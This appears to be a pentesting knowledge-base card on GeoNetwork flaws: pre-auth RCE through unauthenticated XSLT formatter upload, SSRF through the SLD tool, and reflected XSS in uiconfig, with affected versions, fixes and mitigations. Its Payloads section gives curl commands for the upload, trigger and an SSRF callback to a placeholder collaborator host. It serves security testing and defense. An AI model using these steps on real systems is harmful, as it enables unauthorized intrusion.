# GeoNetwork PreAuth RCE / SSRF / XSS

`network-services-pentesting/pentesting-web/geonetwork.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/geonetwork.md)

> GeoNetwork (Java/Spring geospatial metadata catalogue) chain: unauthenticated formatter XSLT upload + unsafe Saxon processing = pre-auth RCE, plus SLD-tool SSRF and reflected uiconfig XSS.

## Fire when you see (fingerprints)
- Routes under /<portal>/api, commonly /srv/api
- GET /srv/api/records/{uuid} (UUID-identified metadata records)
- POST /srv/api/formatters
- GET /srv/api/records/{uuid}/formatters/{formatter}
- POST /srv/api/tools/ogc/sld
- GET /srv/eng/catalog.search
- Optional context path prefix such as /geonetwork
- Non-HttpOnly XSRF-TOKEN cookie


## Detection
- Fingerprint the /srv/api routes and catalog.search; preserve /geonetwork context prefix if present
- Obtain a PUBLIC_RECORD_UUID from anonymously visible catalogue results, confirm with GET /srv/api/records/{uuid}
- White-box: compare @PreAuthorize annotations on every mapped Spring method - addFormatter() lacked hasAuthority('UserAdmin') while list/download/update/delete had it
- Version check against advisory table: formatter upload/XSLT <=4.2.16 and <=4.4.11; SLD SSRF 4.0.0-4.2.16 and 4.4.0-4.4.11; uiconfig XSS 4.4.5-4.4.11


## Exploitation
- Pre-auth RCE: POST multipart file= to /srv/api/formatters (filename becomes formatter name, installs raw .xsl as view.xsl or a ZIP containing view.xsl), then GET /srv/api/records/{uuid}/formatters/{name} to trigger Saxon transform
- Saxon transformer created without JAXP secure processing and without ALLOW_EXTERNAL_FUNCTIONS=false, so XSLT reaches java.lang.Runtime.exec() / java.lang.ProcessBuilder
- SLD SSRF: POST url= to /srv/api/tools/ogc/sld; value passed via new URI() to SLDUtil.parseSLD() which appends service=WMS&request=GetStyles&version=1.1.1&layers=<value> with no allowlist/scheme/private-IP check
- uiconfig reflected XSS: input placed directly as first JS argument of gnGlobalSettings.init(...)


## Escalation
- uiconfig XSS reads non-HttpOnly XSRF-TOKEN cookie to forge authenticated requests (impact beyond alert)
- SSRF is partially non-blind: GeoNetwork fetches URL, parses response as XML, stores transformed SLD, returns a download URL for compatible XML output
- Use harmless marker/time-delay/controlled callback instead of destructive command during authorized tests


## Bypasses
- JS comma operator (SIDE_EFFECT,VALUE_OF_EXPECTED_TYPE) e.g. (alert(1),{}) keeps input a syntactically valid argument when closing the script tag is unnecessary or filtered
- RCE file need not land in webroot - unauthorized formatter creation + public formatter-render route is the complete chain


## Payloads
```
curl -ik -F 'file=@htproof.xsl;filename=htproof.xsl' "$base/srv/api/formatters"
curl -ik "$base/srv/api/records/PUBLIC_RECORD_UUID/formatters/htproof"
curl -ik -X POST '.../srv/api/tools/ogc/sld' -H 'Content-Type: application/x-www-form-urlencoded' --data-urlencode 'url=https://COLLABORATOR/probe' --data-urlencode 'layers=proof' --data-urlencode 'filters={"filters":[]}'
GET /srv/eng/catalog.search?uiconfig=%28alert%281%29%2C%7B%7D%29  (decodes to (alert(1),{}) )
```


## Tools
- curl
- Saxon Java extension XSLT primitive
- OOB collaborator


## Notes
- Fixed in 4.2.17 / 4.4.12; temporary control = deny unauth POST/PUT/PATCH to /geonetwork/srv/api/formatters at reverse proxy
- SLD SSRF fix removes the server-side WMS-fetch path rather than URL filtering
- White-box audit pattern: prioritize create/import/upload/file-writing Spring methods then trace whether the written object is later parsed/compiled/included/executed


## Related
- xslt-server-side-injection-extensible-stylesheet-language-transformations.md (Saxon reflexive Java extension functions)
- SSRF
- reflected XSS
